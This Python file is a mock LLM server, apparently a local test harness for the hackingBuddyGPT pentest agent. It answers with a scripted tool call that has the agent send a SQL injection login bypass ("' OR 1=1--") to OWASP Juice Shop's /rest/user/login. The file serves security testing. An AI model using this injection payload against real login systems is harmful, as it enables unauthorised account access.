#!/usr/bin/env python3
"""Juice Shop variant of security-scan/hackingbuddygpt-local-poc/mock_llm_server.py.
Scripts the first tool-bearing turn to call the http_request capability against
OWASP Juice Shop's real /rest/user/login (JSON POST SQLi auth bypass), instead of
the generic record_note example."""
import json
import sys
import time
from http.server import BaseHTTPRequestHandler, HTTPServer

_calls = []

TOOL_ARGS = {
    "method": "POST",
    "path": "/rest/user/login",
    "body": '{"email":"\' OR 1=1--","password":"x"}',
    "headers": {"Content-Type": "application/json"},
}


class Handler(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        sys.stderr.write("[mock] " + (fmt % args) + "\n")

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(length)
        try:
            req = json.loads(raw) if raw else {}
        except json.JSONDecodeError:
            req = {}
        _calls.append(req)
        print(f"=== REQUEST RECEIVED (call {len(_calls)}) ===", file=sys.stderr)
        print(f"  model={req.get('model')}  has tools={bool(req.get('tools'))}", file=sys.stderr)

        tools = req.get("tools") or []
        if tools:
            fn_name = tools[0]["function"]["name"]
            message = {
                "role": "assistant",
                "content": None,
                "tool_calls": [
                    {
                        "id": "call_1",
                        "type": "function",
                        "function": {
                            "name": fn_name,
                            "arguments": json.dumps(TOOL_ARGS),
                        },
                    }
                ],
            }
            finish_reason = "tool_calls"
        else:
            message = {"role": "assistant", "content": f"MOCK-REPLY-{len(_calls)}: scripted response."}
            finish_reason = "stop"

        body = {
            "id": f"mock-{len(_calls)}",
            "object": "chat.completion",
            "created": int(time.time()),
            "model": req.get("model", "mock-model"),
            "choices": [{"index": 0, "message": message, "finish_reason": finish_reason}],
            "usage": {"prompt_tokens": 1, "completion_tokens": 1, "total_tokens": 2},
        }
        payload = json.dumps(body).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(payload)))
        self.end_headers()
        self.wfile.write(payload)

    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"mock llm ok")


if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8899
    srv = HTTPServer(("127.0.0.1", port), Handler)
    print(f"mock LLM server (hackingBuddyGPT/litellm, Juice Shop variant) on 127.0.0.1:{port}", file=sys.stderr)
    srv.serve_forever()
